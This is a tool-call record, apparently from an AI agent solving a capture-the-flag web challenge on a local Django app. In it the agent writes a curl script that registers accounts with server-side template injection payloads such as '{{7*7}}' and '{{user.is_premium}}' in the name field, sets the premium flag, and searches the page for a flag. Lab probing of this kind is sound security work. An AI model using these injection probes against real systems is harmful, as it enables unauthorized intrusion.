# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"cat \u003e /tmp/regP.sh \u003c\u003c 'SCRIPT'\n#!/bin/bash\nB=http://127.0.0.1:32823\nreg_login(){\n  J=/tmp/pp_$1.txt; rm -f $J\n  tok(){ grep -o 'csrfmiddlewaretoken\" value=\"[^\"]*\"' \"$2\" | cut -d'\"' -f3; }\n  curl -s -c $J $B/accounts/register/step1/ -o /tmp/p1.html; P=$(tok x /tmp/p1.html)\n  curl -s -b $J -c $J --data-urlencode \"csrfmiddlewaretoken=$P\" --data-urlencode \"name=$2\" --data-urlencode 'password=SuperSecurePass123' $B/accounts/register/step1/ -o /dev/null\n  curl -s -b $J -c $J $B/accounts/register/step2/ -o /tmp/p2.html; P2=$(tok x /tmp/p2.html)\n  curl -s -b $J -c $J --data-urlencode \"csrfmiddlewaretoken=$P2\" --data-urlencode \"email=pp$1@test.local\" $B/accounts/register/step2/ -o /dev/null\n  curl -s -b $J -c $J $B/accounts/register/step3/ -o /tmp/p3.html; P3=$(tok x /tmp/p3.html)\n  S=$(curl -s -b $J -c $J --data-urlencode \"csrfmiddlewaretoken=$P3\" --data-urlencode 'is_premium=on' -o /dev/null -w '%{http_code}' $B/accounts/register/step3/)\n  curl -s -b $J -c $J $B/accounts/login/ -o /tmp/p4.html; PL=$(tok x /tmp/p4.html)\n  L=$(curl -s -b $J -c $J --data-urlencode \"csrfmiddlewaretoken=$PL\" --data-urlencode \"username=pp$1@test.local\" --data-urlencode 'password=SuperSecurePass123' -o /dev/null -w '%{http_code}' $B/accounts/login/)\n  echo \"== case $1 name=[$2] s3=$S login=$L\"\n  if [ \"$L\" = \"302\" ]; then\n    curl -s -b $J -c $J -L $B/accounts/home/ -o /tmp/ph_$1.html\n    grep -o 'Welcome, [^\u003c]*' /tmp/ph_$1.html | head -1\n    grep -oE 'Premium[^\u003c]*|49|flag[^\u003c]*' /tmp/ph_$1.html | head -3\n  fi\n}\nreg_login 1 'A{% if 1 %}B{% endif %}C'\nreg_login 2 'plain{{7*7}}'\nreg_login 3 '{{user.is_premium}}'\nexit 0\nSCRIPT\nbash /tmp/regP.sh"},"identifier":"premium_blocktag_probe"}
```

